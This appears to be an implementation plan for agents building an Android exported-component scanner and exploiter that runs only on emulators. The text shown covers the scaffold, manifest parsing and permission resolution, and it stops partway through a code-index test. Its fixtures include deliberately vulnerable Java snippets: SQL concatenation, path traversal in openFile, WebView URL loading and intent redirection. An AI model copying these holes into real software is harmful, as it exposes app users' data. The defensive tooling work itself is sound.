# Exported Component Scanner (aecs) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A Python CLI (`aecs`) that decompiles an APK, finds exported components, flags likely-vulnerable ones, and tries to exploit them on an Android emulator through adb, writing evidence and replayable commands.

**Architecture:** A static stage (apktool + jadx → manifest model, permission resolution, grep-level code index) feeds four plugins (activity, provider, receiver, service). Each plugin `detect()`s candidates and `exploit()`s them through an `ExploitContext` that wraps an `Executor` (adb) and an `EvidenceCollector`. A runner wires the stages, manages the emulator (snapshot reset, install, launch), and a report module writes `findings.json` / `findings.md`.

**Tech Stack:** Python 3.12, uv, typer, pytest; external tools: apktool, jadx, Android SDK platform-tools (adb) and emulator; Gradle + Android Gradle Plugin for the test app only.

**Spec:** `docs/superpowers/specs/2026-12-12-exported-component-scanner-design.md`

## Global Constraints

- Python `>=3.12`; the only runtime dependency is `typer>=0.12`; dev dependency `pytest>=8`. Run everything through `uv run`.
- Only `aecs/proc.py` spawns subprocesses with `subprocess.run`. The single exception is `aecs/device/emulator.py:boot_avd`, which uses `subprocess.Popen` for the long-running emulator process.
- adbd must stay unprivileged: payload commands run as uid 2000 (`shell`). Root is used only through `su 0` (`Executor.root_shell`) to read evidence. Never call `adb root`.
- Payloads are sent only through `ExploitContext.deliver()`, which records the replay command and is paced to at least 1 s between commands.
- No provider writes unless `--allow-writes`; any marker row inserted is deleted in the same check.
- Provider evidence keeps at most 3 rows with values redacted to type/length. Path-traversal evidence keeps size and sha256, never file contents.
- `findings.md` contains no severity, CVSS or impact prose.
- Exploitation refuses to run unless `ro.kernel.qemu` or `ro.boot.qemu` is `1`, or `--i-own-this-device` is passed.
- Finding statuses are exactly: `confirmed`, `candidate`, `blocked`, `requires-privileged`, `crash`, `error`.

## File Structure

```
pyproject.toml                      project, script entry point, pytest config
.gitignore
aecs/__init__.py
aecs/proc.py                        run(): the one subprocess wrapper + run.log
aecs/tools.py                       find_tool()/require(): PATH + Android SDK lookup
aecs/doctor.py                      prerequisite checks for `aecs doctor`
aecs/cli.py                         typer app: scan, doctor
aecs/runner.py                      pipeline: static → detect → device → exploit → report
aecs/report/__init__.py
aecs/report/models.py               ComponentType, Status, PermLevel, PermInfo, Component, Candidate, Finding
aecs/report/writers.py              findings.json, findings.md
aecs/static/__init__.py
aecs/static/decompile.py            apktool + jadx with sha256 cache; split-APK base selection
aecs/static/manifest.py             AndroidManifest.xml → Manifest(components, declared permissions)
aecs/static/permissions.py          protection level resolution, path-permissions
aecs/static/framework_permissions.json
aecs/static/code.py                 CodeIndex over jadx sources
aecs/device/__init__.py
aecs/device/executor.py             Executor protocol, AdbExecutor
aecs/device/evidence.py             EvidenceCollector + pure helpers (diff, denial, crash)
aecs/device/emulator.py             device selection, boot, snapshot, uid checks, install
aecs/plugins/__init__.py
aecs/plugins/base.py                Plugin protocol, ExploitContext, Options, gate(), extra_args(), state_change()
aecs/plugins/activity.py
aecs/plugins/provider.py
aecs/plugins/receiver.py
aecs/plugins/service.py
tests/__init__.py
tests/fakes.py                      FakeExecutor, comp(), code_with(), make_ctx()
tests/test_*.py
testapp/                            deliberately vulnerable Java app (integration only)
```

---

### Task 1: Project scaffold, models, subprocess wrapper

**Files:**
- Create: `pyproject.toml`, `.gitignore`, `aecs/__init__.py`, `aecs/report/__init__.py`, `aecs/report/models.py`, `aecs/proc.py`, `tests/__init__.py`
- Test: `tests/test_models.py`, `tests/test_proc.py`

**Interfaces:**
- Consumes: nothing.
- Produces:
  - `aecs.report.models`: `ComponentType` (StrEnum: ACTIVITY, PROVIDER, RECEIVER, SERVICE), `Status` (StrEnum: CONFIRMED, CANDIDATE, BLOCKED, REQUIRES_PRIVILEGED, CRASH, ERROR), `PermLevel` (StrEnum: NONE, NORMAL, DANGEROUS, PRIVILEGED, UNDEFINED), `PermInfo(name: str|None, level: PermLevel, assumed: bool=False)`, `NO_PERM`, `IntentFilter`, `PathPermission`, `Component` (with `.flat`, `.short`), `Candidate(component, check, perm, params={}, notes=[], final_status=None)`, `Finding` with `Finding.from_candidate(fid, cand, status, notes=None, replay=None, evidence=None, delivered_as=None)` and `.to_dict()`.
  - `aecs.proc`: `Result(cmd, code, out, err)` with `.ok`; `run(cmd: list[str], timeout: float = 120, cwd: Path|None = None) -> Result`; `set_log(path: Path|None)`; exceptions `ToolMissing`, `ProcTimeout`.

- [ ] **Step 1: Create project files**

`pyproject.toml`:
```toml
[project]
name = "aecs"
version = "0.1.0"
description = "Android exported component scanner"
requires-python = ">=3.12"
dependencies = ["typer>=0.12"]

[project.scripts]
aecs = "aecs.cli:app"

[dependency-groups]
dev = ["pytest>=8"]

[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.targets.wheel]
packages = ["aecs"]

[tool.pytest.ini_options]
markers = ["device: needs the Android SDK, Gradle and a running emulator"]
addopts = "-m 'not device'"
```

`.gitignore`:
```
.venv/
__pycache__/
*.pyc
.aecs-cache/
results/
testapp/.gradle/
testapp/build/
testapp/app/build/
testapp/local.properties
```

Create empty files: `aecs/__init__.py`, `aecs/report/__init__.py`, `tests/__init__.py`.

Run: `uv sync`
Expected: creates `.venv` and installs typer and pytest.

- [ ] **Step 2: Write the failing tests**

`tests/test_models.py`:
```python
from aecs.report.models import (
    Candidate, Component, ComponentType, Finding, PermInfo, PermLevel, Status,
)


def _comp():
    return Component(type=ComponentType.ACTIVITY, name="com.t.Hidden", cls="com.t.Hidden",
                     package="com.t", exported=True)


def test_component_flat_and_short():
    c = _comp()
    assert c.flat == "com.t/com.t.Hidden"
    assert c.short == "Hidden"


def test_finding_from_candidate_copies_fields():
    perm = PermInfo("android.permission.FOO", PermLevel.PRIVILEGED, assumed=True)
    cand = Candidate(_comp(), "direct-launch", perm, notes=["from detect"])
    f = Finding.from_candidate("001-direct-launch", cand, Status.CANDIDATE,
                               notes=["extra"], replay=["adb shell x"])
    assert f.component == "com.t.Hidden"
    assert f.effective_permission == "android.permission.FOO"
    assert f.protection_level == "privileged (assumed)"
    assert f.notes == ["from detect", "extra"]
    assert f.replay == ["adb shell x"]
    assert f.delivered_as is None
    assert f.to_dict()["status"] == "candidate"
```

`tests/test_proc.py`:
```python
import sys

import pytest

from aecs import proc


def test_run_captures_output_and_logs(tmp_path):
    log = tmp_path / "run.log"
    proc.set_log(log)
    try:
        r = proc.run([sys.executable, "-c", 'import sys; print("hi"); sys.exit(3)'])
    finally:
        proc.set_log(None)
    assert r.out.strip() == "hi"
    assert r.code == 3 and not r.ok
    text = log.read_text()
    assert 'print("hi")' in text and "[exit 3]" in text


def test_missing_tool_raises():
    with pytest.raises(proc.ToolMissing):
        proc.run(["definitely-not-a-tool-aecs"])


def test_timeout_raises():
    with pytest.raises(proc.ProcTimeout):
        proc.run([sys.executable, "-c", "import time; time.sleep(5)"], timeout=0.5)
```

- [ ] **Step 3: Run tests to verify they fail**

Run: `uv run pytest tests/test_models.py tests/test_proc.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.report.models'` / `aecs.proc`.

- [ ] **Step 4: Implement models and proc**

`aecs/report/models.py`:
```python
from __future__ import annotations

from dataclasses import asdict, dataclass, field
from enum import StrEnum


class ComponentType(StrEnum):
    ACTIVITY = "activity"
    PROVIDER = "provider"
    RECEIVER = "receiver"
    SERVICE = "service"


class Status(StrEnum):
    CONFIRMED = "confirmed"
    CANDIDATE = "candidate"
    BLOCKED = "blocked"
    REQUIRES_PRIVILEGED = "requires-privileged"
    CRASH = "crash"
    ERROR = "error"


class PermLevel(StrEnum):
    NONE = "none"
    NORMAL = "normal"
    DANGEROUS = "dangerous"
    PRIVILEGED = "privileged"
    UNDEFINED = "undefined"


@dataclass(frozen=True)
class PermInfo:
    name: str | None
    level: PermLevel
    assumed: bool = False


NO_PERM = PermInfo(None, PermLevel.NONE)


@dataclass
class IntentFilter:
    actions: list[str] = field(default_factory=list)
    categories: list[str] = field(default_factory=list)
    schemes: list[str] = field(default_factory=list)


@dataclass
class PathPermission:
    path: str | None = None
    path_prefix: str | None = None
    path_pattern: str | None = None
    permission: str | None = None
    read_permission: str | None = None
    write_permission: str | None = None
    read: PermInfo = NO_PERM
    write: PermInfo = NO_PERM


@dataclass
class Component:
    type: ComponentType
    name: str
    cls: str
    package: str
    exported: bool
    enabled: bool = True
    permission: str | None = None
    read_permission: str | None = None
    write_permission: str | None = None
    authorities: list[str] = field(default_factory=list)
    grant_uri_permissions: bool = False
    path_permissions: list[PathPermission] = field(default_factory=list)
    intent_filters: list[IntentFilter] = field(default_factory=list)
    is_launcher: bool = False
    perm: PermInfo = NO_PERM
    read_perm: PermInfo = NO_PERM
    write_perm: PermInfo = NO_PERM

    @property
    def flat(self) -> str:
        return f"{self.package}/{self.name}"

    @property
    def short(self) -> str:
        return self.name.rsplit(".", 1)[-1]


@dataclass
class Candidate:
    component: Component
    check: str
    perm: PermInfo
    params: dict = field(default_factory=dict)
    notes: list[str] = field(default_factory=list)
    final_status: Status | None = None


@dataclass
class Finding:
    id: str
    component: str
    component_type: ComponentType
    check: str
    status: Status
    effective_permission: str | None
    protection_level: str
    delivered_as: str | None = None
    replay: list[str] = field(default_factory=list)
    evidence: list[str] = field(default_factory=list)
    notes: list[str] = field(default_factory=list)

    @classmethod
    def from_candidate(cls, fid: str, cand: Candidate, status: Status, notes=None,
                       replay=None, evidence=None, delivered_as=None) -> Finding:
        level = cand.perm.level.value + (" (assumed)" if cand.perm.assumed else "")
        return cls(
            id=fid,
            component=cand.component.name,
            component_type=cand.component.type,
            check=cand.check,
            status=status,
            effective_permission=cand.perm.name,
            protection_level=level,
            delivered_as=delivered_as,
            replay=list(replay or []),
            evidence=list(evidence or []),
            notes=[*cand.notes, *(notes or [])],
        )

    def to_dict(self) -> dict:
        return asdict(self)
```

`aecs/proc.py`:
```python
from __future__ import annotations

import shlex
import subprocess
from dataclasses import dataclass
from pathlib import Path


class ToolMissing(RuntimeError):
    pass


class ProcTimeout(RuntimeError):
    pass


@dataclass
class Result:
    cmd: list[str]
    code: int
    out: str
    err: str

    @property
    def ok(self) -> bool:
        return self.code == 0


_log_path: Path | None = None
_MAX_LOGGED = 4000


def set_log(path: Path | None) -> None:
    global _log_path
    _log_path = path


def _log(entry: str) -> None:
    if _log_path is not None:
        with _log_path.open("a", encoding="utf-8") as f:
            f.write(entry)


def _trunc(text: str) -> str:
    if len(text) <= _MAX_LOGGED:
        return text
    return text[:_MAX_LOGGED] + f"\n... [{len(text) - _MAX_LOGGED} more chars]\n"


def run(cmd: list[str], timeout: float = 120, cwd: Path | None = None) -> Result:
    line = shlex.join(cmd)
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, errors="replace",
                           timeout=timeout, cwd=cwd)
    except FileNotFoundError as e:
        _log(f"$ {line}\n!! tool not found\n\n")
        raise ToolMissing(cmd[0]) from e
    except subprocess.TimeoutExpired as e:
        _log(f"$ {line}\n!! timed out after {timeout}s\n\n")
        raise ProcTimeout(f"timed out after {timeout}s: {line}") from e
    _log(f"$ {line}\n[exit {p.returncode}]\n{_trunc(p.stdout)}{_trunc(p.stderr)}\n")
    return Result(cmd, p.returncode, p.stdout, p.stderr)
```

- [ ] **Step 5: Run tests to verify they pass**

Run: `uv run pytest tests/test_models.py tests/test_proc.py -v`
Expected: 5 passed.

- [ ] **Step 6: Commit**

```bash
git add pyproject.toml uv.lock .gitignore aecs tests
git commit -m "feat: project scaffold, report models, subprocess wrapper"
```

---

### Task 2: Manifest parsing

**Files:**
- Create: `aecs/static/__init__.py` (empty), `aecs/static/manifest.py`
- Test: `tests/test_manifest.py`

**Interfaces:**
- Consumes: `Component`, `ComponentType`, `IntentFilter`, `PathPermission` from Task 1.
- Produces: `Manifest(package: str, target_sdk: int, components: list[Component], declared_permissions: dict[str, str])`; `parse_manifest(manifest_path: Path, target_sdk: int) -> Manifest`; `read_target_sdk(apktool_yml: Path) -> int`. `Component.permission` already holds the application-level permission when the component has none.

- [ ] **Step 1: Write the failing tests**

`tests/test_manifest.py`:
```python
from aecs.report.models import ComponentType
from aecs.static.manifest import parse_manifest, read_target_sdk

MANIFEST = """<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.t">
  <permission android:name="com.t.INTERNAL" android:protectionLevel="signature"/>
  <application android:label="t">
    <activity android:name=".Main" android:exported="true">
      <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
      </intent-filter>
    </activity>
    <activity android:name="com.t.Hidden" android:exported="true"/>
    <activity android:name=".Implicit">
      <intent-filter><action android:name="com.t.OPEN"/></intent-filter>
    </activity>
    <activity android:name=".Internal"/>
    <activity-alias android:name=".Alias" android:targetActivity=".Hidden" android:exported="true"/>
    <provider android:name=".Prov" android:authorities="com.t.a;com.t.b"
              android:readPermission="com.t.INTERNAL" android:grantUriPermissions="true">
      <path-permission android:pathPrefix="/public" android:readPermission="com.t.PUBLIC"/>
    </provider>
    <receiver android:name=".Rcv" android:exported="true" android:permission="com.t.INTERNAL"/>
    <service android:name=".Svc" android:exported="true" android:enabled="false"/>
  </application>
</manifest>
"""


def _parse(tmp_path, text=MANIFEST, target=33):
    p = tmp_path / "AndroidManifest.xml"
    p.write_text(text)
    m = parse_manifest(p, target)
    return m, {c.name: c for c in m.components}


def test_components_and_export_rules(tmp_path):
    m, by = _parse(tmp_path)
    assert m.package == "com.t"
    assert m.declared_permissions == {"com.t.INTERNAL": "signature"}
    assert by["com.t.Main"].is_launcher
    assert by["com.t.Hidden"].exported and not by["com.t.Hidden"].is_launcher
    assert by["com.t.Implicit"].exported            # intent-filter, no attribute
    assert not by["com.t.Internal"].exported
    assert by["com.t.Alias"].cls == "com.t.Hidden"
    assert by["com.t.Alias"].type is ComponentType.ACTIVITY
    assert by["com.t.Rcv"].permission == "com.t.INTERNAL"
    assert not by["com.t.Svc"].enabled


def test_provider_fields_and_default_export(tmp_path):
    _, by = _parse(tmp_path, target=33)
    prov = by["com.t.Prov"]
    assert not prov.exported
    assert prov.authorities == ["com.t.a", "com.t.b"]
    assert prov.read_permission == "com.t.INTERNAL"
    assert prov.grant_uri_permissions
    assert prov.path_permissions[0].path_prefix == "/public"
    assert prov.path_permissions[0].read_permission == "com.t.PUBLIC"
    _, by16 = _parse(tmp_path, target=16)
    assert by16["com.t.Prov"].exported


def test_application_permission_is_inherited(tmp_path):
    text = """<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.t">
      <application android:permission="com.t.APP">
        <activity android:name=".A" android:exported="true"/>
        <activity android:name=".B" android:exported="true" android:permission="com.t.OWN"/>
      </application></manifest>"""
    _, by = _parse(tmp_path, text)
    assert by["com.t.A"].permission == "com.t.APP"
    assert by["com.t.B"].permission == "com.t.OWN"


def test_read_target_sdk(tmp_path):
    y = tmp_path / "apktool.yml"
    y.write_text("sdkInfo:\n  minSdkVersion: '21'\n  targetSdkVersion: '33'\n")
    assert read_target_sdk(y) == 33
    y.write_text("sdkInfo:\n  minSdkVersion: 21\n")
    assert read_target_sdk(y) == 21
    y.write_text("")
    assert read_target_sdk(y) == 1
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_manifest.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.static'`.

- [ ] **Step 3: Implement**

Create empty `aecs/static/__init__.py`.

`aecs/static/manifest.py`:
```python
from __future__ import annotations

import re
import xml.etree.ElementTree as ET
from dataclasses import dataclass
from pathlib import Path

from aecs.report.models import Component, ComponentType, IntentFilter, PathPermission

A = "{http://schemas.android.com/apk/res/android}"
TAGS = {
    "activity": ComponentType.ACTIVITY,
    "activity-alias": ComponentType.ACTIVITY,
    "service": ComponentType.SERVICE,
    "receiver": ComponentType.RECEIVER,
    "provider": ComponentType.PROVIDER,
}
LAUNCHER_CATEGORIES = {"android.intent.category.LAUNCHER",
                       "android.intent.category.LEANBACK_LAUNCHER"}


@dataclass
class Manifest:
    package: str
    target_sdk: int
    components: list[Component]
    declared_permissions: dict[str, str]


def read_target_sdk(apktool_yml: Path) -> int:
    text = apktool_yml.read_text(errors="replace") if apktool_yml.exists() else ""
    for key in ("targetSdkVersion", "minSdkVersion"):
        m = re.search(rf"{key}:\s*'?(\d+)", text)
        if m:
            return int(m.group(1))
    return 1


def _bool(value: str | None, default: bool) -> bool:
    if value is None:
        return default
    return value.strip().lower() == "true"


def _qualify(name: str, package: str) -> str:
    if name.startswith("."):
        return package + name
    if "." not in name:
        return f"{package}.{name}"
    return name


def _filter(el: ET.Element) -> IntentFilter:
    return IntentFilter(
        actions=[a.get(A + "name") for a in el.findall("action") if a.get(A + "name")],
        categories=[c.get(A + "name") for c in el.findall("category") if c.get(A + "name")],
        schemes=[d.get(A + "scheme") for d in el.findall("data") if d.get(A + "scheme")],
    )


def _path_permission(el: ET.Element) -> PathPermission:
    return PathPermission(
        path=el.get(A + "path"),
        path_prefix=el.get(A + "pathPrefix"),
        path_pattern=el.get(A + "pathPattern"),
        permission=el.get(A + "permission"),
        read_permission=el.get(A + "readPermission"),
        write_permission=el.get(A + "writePermission"),
    )


def parse_manifest(manifest_path: Path, target_sdk: int) -> Manifest:
    root = ET.parse(manifest_path).getroot()
    package = root.get("package", "")
    declared = {p.get(A + "name"): p.get(A + "protectionLevel", "normal")
                for p in root.findall("permission") if p.get(A + "name")}
    app = root.find("application")
    components: list[Component] = []
    if app is not None:
        app_perm = app.get(A + "permission")
        for el in app:
            ctype = TAGS.get(el.tag)
            if ctype is None or not el.get(A + "name"):
                continue
            name = _qualify(el.get(A + "name"), package)
            if el.tag == "activity-alias" and el.get(A + "targetActivity"):
                cls = _qualify(el.get(A + "targetActivity"), package)
            else:
                cls = name
            filters = [_filter(f) for f in el.findall("intent-filter")]
            default_exported = target_sdk <= 16 if ctype is ComponentType.PROVIDER else bool(filters)
            components.append(Component(
                type=ctype,
                name=name,
                cls=cls,
                package=package,
                exported=_bool(el.get(A + "exported"), default_exported),
                enabled=_bool(el.get(A + "enabled"), True),
                permission=el.get(A + "permission") or app_perm,
                read_permission=el.get(A + "readPermission"),
                write_permission=el.get(A + "writePermission"),
                authorities=[a for a in (el.get(A + "authorities") or "").split(";") if a],
                grant_uri_permissions=_bool(el.get(A + "grantUriPermissions"), False),
                path_permissions=[_path_permission(p) for p in el.findall("path-permission")],
                intent_filters=filters,
                is_launcher=ctype is ComponentType.ACTIVITY and any(
                    "android.intent.action.MAIN" in f.actions and LAUNCHER_CATEGORIES & set(f.categories)
                    for f in filters),
            ))
    return Manifest(package, target_sdk, components, declared)
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_manifest.py -v`
Expected: 4 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/static tests/test_manifest.py
git commit -m "feat: parse decoded AndroidManifest into component models"
```

---

### Task 3: Permission resolution

**Files:**
- Create: `aecs/static/permissions.py`, `aecs/static/framework_permissions.json`
- Test: `tests/test_permissions.py`

**Interfaces:**
- Consumes: `Component`, `PathPermission`, `PermInfo`, `PermLevel`, `NO_PERM` (Task 1).
- Produces: `level_from_protection(pl: str) -> PermLevel`; `resolve(name: str|None, declared: dict[str,str]) -> PermInfo`; `annotate(components: list[Component], declared: dict[str,str]) -> None` (fills `perm`, `read_perm`, `write_perm`, and each `PathPermission.read/.write`); `for_path(comp: Component, path: str, mode: str) -> PermInfo` with `mode` in `{"read","write"}` and `path` relative without leading slash (`""` = root).

- [ ] **Step 1: Write the failing tests**

`tests/test_permissions.py`:
```python
import pytest

from aecs.report.models import (
    Component, ComponentType, PathPermission, PermLevel,
)
from aecs.static.permissions import annotate, for_path, level_from_protection, resolve


@pytest.mark.parametrize("pl,level", [
    ("signature", PermLevel.PRIVILEGED),
    ("signature|privileged", PermLevel.PRIVILEGED),
    ("signatureOrSystem", PermLevel.PRIVILEGED),
    ("internal|role", PermLevel.PRIVILEGED),
    ("dangerous", PermLevel.DANGEROUS),
    ("normal", PermLevel.NORMAL),
    ("0x00000002", PermLevel.PRIVILEGED),
    ("0x1", PermLevel.DANGEROUS),
    ("", PermLevel.NORMAL),
])
def test_level_from_protection(pl, level):
    assert level_from_protection(pl) is level


def test_resolve_sources():
    declared = {"com.t.SIG": "signature", "com.t.NORM": "normal"}
    assert resolve(None, declared).level is PermLevel.NONE
    assert resolve("com.t.SIG", declared).level is PermLevel.PRIVILEGED
    assert resolve("com.t.NORM", declared).level is PermLevel.NORMAL
    assert resolve("android.permission.INTERNET", declared).level is PermLevel.NORMAL
    job = resolve("android.permission.BIND_JOB_SERVICE", declared)
    assert job.level is PermLevel.PRIVILEGED and not job.assumed
    unknown_fw = resolve("android.permission.SOMETHING_NEW", declared)
    assert unknown_fw.level is PermLevel.PRIVILEGED and unknown_fw.assumed
    assert resolve("com.other.CUSTOM", declared).level is PermLevel.UNDEFINED


def _provider():
    return Component(
        type=ComponentType.PROVIDER, name="com.t.P", cls="com.t.P", package="com.t",
        exported=True, read_permission="com.t.SIG",
        path_permissions=[
            PathPermission(path_prefix="/public", read_permission="com.t.NORM"),
            PathPermission(path_pattern="/files/.*", permission="com.t.SIG"),
        ])


def test_annotate_and_for_path():
    declared = {"com.t.SIG": "signature", "com.t.NORM": "normal"}
    p = _provider()
    annotate([p], declared)
    assert p.read_perm.level is PermLevel.PRIVILEGED
    assert p.write_perm.level is PermLevel.NONE
    # a weaker path-permission opens that path
    assert for_path(p, "public/items", "read").level is PermLevel.NORMAL
    assert for_path(p, "other", "read").level is PermLevel.PRIVILEGED
    # a path-permission restricts a path the provider leaves open for writes
    assert for_path(p, "files/x", "write").level is PermLevel.PRIVILEGED
    assert for_path(p, "", "write").level is PermLevel.NONE
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_permissions.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.static.permissions'`.

- [ ] **Step 3: Implement**

`aecs/static/framework_permissions.json`:
```json
{
  "android.permission.INTERNET": "normal",
  "android.permission.ACCESS_NETWORK_STATE": "normal",
  "android.permission.ACCESS_WIFI_STATE": "normal",
  "android.permission.WAKE_LOCK": "normal",
  "android.permission.VIBRATE": "normal",
  "android.permission.RECEIVE_BOOT_COMPLETED": "normal",
  "android.permission.FOREGROUND_SERVICE": "normal",
  "android.permission.READ_CONTACTS": "dangerous",
  "android.permission.WRITE_CONTACTS": "dangerous",
  "android.permission.CAMERA": "dangerous",
  "android.permission.RECORD_AUDIO": "dangerous",
  "android.permission.ACCESS_FINE_LOCATION": "dangerous",
  "android.permission.ACCESS_COARSE_LOCATION": "dangerous",
  "android.permission.READ_EXTERNAL_STORAGE": "dangerous",
  "android.permission.WRITE_EXTERNAL_STORAGE": "dangerous",
  "android.permission.READ_PHONE_STATE": "dangerous",
  "android.permission.CALL_PHONE": "dangerous",
  "android.permission.READ_SMS": "dangerous",
  "android.permission.SEND_SMS": "dangerous",
  "android.permission.RECEIVE_SMS": "dangerous",
  "android.permission.POST_NOTIFICATIONS": "dangerous",
  "android.permission.BIND_JOB_SERVICE": "signature",
  "android.permission.BIND_NOTIFICATION_LISTENER_SERVICE": "signature",
  "android.permission.BIND_ACCESSIBILITY_SERVICE": "signature",
  "android.permission.BIND_DEVICE_ADMIN": "signature",
  "android.permission.BIND_INPUT_METHOD": "signature",
  "android.permission.BIND_VPN_SERVICE": "signature",
  "android.permission.BIND_WALLPAPER": "signature|privileged",
  "android.permission.BIND_REMOTEVIEWS": "signature|privileged",
  "android.permission.BIND_TEXT_SERVICE": "signature",
  "android.permission.BIND_PRINT_SERVICE": "signature",
  "android.permission.BIND_NFC_SERVICE": "signature",
  "android.permission.BIND_QUICK_SETTINGS_TILE": "signature",
  "android.permission.BIND_AUTOFILL_SERVICE": "signature",
  "android.permission.BIND_CHOOSER_TARGET_SERVICE": "signature",
  "android.permission.BIND_CONDITION_PROVIDER_SERVICE": "signature",
  "android.permission.BIND_DREAM_SERVICE": "signature",
  "android.permission.BIND_TELECOM_CONNECTION_SERVICE": "signature|privileged",
  "android.permission.BIND_CARRIER_SERVICES": "signature|privileged",
  "android.permission.BROADCAST_SMS": "signature",
  "android.permission.BROADCAST_WAP_PUSH": "signature",
  "com.google.android.c2dm.permission.SEND": "signature"
}
```

`aecs/static/permissions.py`:
```python
from __future__ import annotations

import json
import re
from functools import cache
from importlib import resources

from aecs.report.models import NO_PERM, Component, PathPermission, PermInfo, PermLevel

_PRIVILEGED_NAMES = {"signature", "signatureorsystem", "internal", "privileged", "system"}
_HEX_BASE = {0: PermLevel.NORMAL, 1: PermLevel.DANGEROUS, 2: PermLevel.PRIVILEGED,
             3: PermLevel.PRIVILEGED, 4: PermLevel.PRIVILEGED}
_FRAMEWORK_PREFIXES = ("android.permission.", "android.", "com.android.")
_RANK = {PermLevel.NONE: 0, PermLevel.NORMAL: 1, PermLevel.UNDEFINED: 2,
         PermLevel.DANGEROUS: 3, PermLevel.PRIVILEGED: 4}


@cache
def _framework() -> dict[str, str]:
    text = resources.files("aecs.static").joinpath("framework_permissions.json").read_text()
    return json.loads(text)


def level_from_protection(pl: str) -> PermLevel:
    pl = (pl or "").strip()
    if pl.lower().startswith("0x"):
        return _HEX_BASE.get(int(pl, 16) & 0xF, PermLevel.NORMAL)
    parts = {p.strip().lower() for p in re.split(r"[|,]", pl) if p.strip()}
    if parts & _PRIVILEGED_NAMES:
        return PermLevel.PRIVILEGED
    if "dangerous" in parts:
        return PermLevel.DANGEROUS
    return PermLevel.NORMAL


def resolve(name: str | None, declared: dict[str, str]) -> PermInfo:
    if not name:
        return NO_PERM
    if name in declared:
        return PermInfo(name, level_from_protection(declared[name]))
    framework = _framework()
    if name in framework:
        return PermInfo(name, level_from_protection(framework[name]))
    if name.startswith(_FRAMEWORK_PREFIXES):
        return PermInfo(name, PermLevel.PRIVILEGED, assumed=True)
    return PermInfo(name, PermLevel.UNDEFINED)


def annotate(components: list[Component], declared: dict[str, str]) -> None:
    for c in components:
        c.perm = resolve(c.permission, declared)
        c.read_perm = resolve(c.read_permission or c.permission, declared)
        c.write_perm = resolve(c.write_permission or c.permission, declared)
        for pp in c.path_permissions:
            pp.read = resolve(pp.read_permission or pp.permission, declared)
            pp.write = resolve(pp.write_permission or pp.permission, declared)


def _pattern_to_regex(pattern: str) -> str:
    out, i = [], 0
    while i < len(pattern):
        ch = pattern[i]
        if ch == "\\" and i + 1 < len(pattern):
            out.append(re.escape(pattern[i + 1]))
            i += 2
            continue
        out.append(ch if ch in ".*" else re.escape(ch))
        i += 1
    return "".join(out)


def _matches(pp: PathPermission, path: str) -> bool:
    if pp.path is not None:
        return path == pp.path
    if pp.path_prefix is not None:
        return path.startswith(pp.path_prefix)
    if pp.path_pattern is not None:
        return re.fullmatch(_pattern_to_regex(pp.path_pattern), path) is not None
    return False


def for_path(comp: Component, path: str, mode: str) -> PermInfo:
    """Permission an unprivileged caller must hold to `mode` ('read'/'write') this provider path.

    Android grants access if the caller holds the provider permission OR a matching
    path-permission; a matching path-permission also removes default access when the
    provider itself has none. So the effective requirement is the weakest of them.
    """
    full = "/" + path.lstrip("/")
    base = comp.read_perm if mode == "read" else comp.write_perm
    matched = [pp.read if mode == "read" else pp.write
               for pp in comp.path_permissions if _matches(pp, full)]
    matched = [m for m in matched if m.level is not PermLevel.NONE]
    if not matched:
        return base
    options = matched + ([base] if base.level is not PermLevel.NONE else [])
    return min(options, key=lambda info: _RANK[info.level])
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_permissions.py -v`
Expected: 11 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/static/permissions.py aecs/static/framework_permissions.json tests/test_permissions.py
git commit -m "feat: resolve effective permissions and protection levels"
```

---

### Task 4: Code index over jadx sources

**Files:**
- Create: `aecs/static/code.py`
- Test: `tests/test_code.py`

**Interfaces:**
- Consumes: nothing from earlier tasks.
- Produces: `CodeIndex(sources_dir: Path | None)` with `has_class(cls) -> bool`, `source(cls) -> str | None`, `extras(cls) -> dict[str, str]` (key → type name like `"String"`, `"Int"`, `"Parcelable"`), `sinks(cls) -> set[str]` (names: `webview_load`, `raw_query`, `query_builder`, `strict_builder`, `open_file`, `uri_path`, `new_file`, `intent_from_extra`, `starts_intent`, `get_data`, `on_start_command`, `on_bind`, `on_bind_null`), `stub_names(cls) -> list[str]`, `provider_paths(cls, authorities: list[str]) -> list[str]` (concrete, no leading slash, root excluded).

- [ ] **Step 1: Write the failing tests**

`tests/test_code.py`:
```python
from aecs.static.code import CodeIndex

WEB = """package com.t;
public class Web extends Activity {
    protected void onCreate(Bundle b) {
        String url = getIntent().getStringExtra("url");
        boolean dbg = getIntent().getBooleanExtra("debug", false);
        Intent next = (Intent) getIntent().getParcelableExtra("next");
        startActivity(next);
        this.webView.loadUrl(url);
    }
}
"""
PROV = """package com.t;
public class Prov extends ContentProvider {
    static { MATCHER.addURI("com.t.a", "items/#", 1); MATCHER.addURI(AUTH, "users", 2); }
    static final String F = "content://com.t.a/files/x";
    public Cursor query(Uri uri, String[] p, String s, String[] a, String o) {
        SQLiteQueryBuilder qb = new SQLiteQueryBuilder();
        return db.rawQuery("select * from t where " + s, null);
    }
    public ParcelFileDescriptor openFile(Uri uri, String mode) {
        return ParcelFileDescriptor.open(new File(dir, uri.getLastPathSegment()), 268435456);
    }
}
"""
OTHER = """package com.t;
class Other { void x() { m.addURI("com.t.a", "other/*", 3); m.addURI("com.zzz", "nope", 4); } }
"""
SVC = """package com.t;
public class Svc extends Service {
    public int onStartCommand(Intent intent, int flags, int id) { return 2; }
    public IBinder onBind(Intent intent) {
        return null;
    }
}
"""
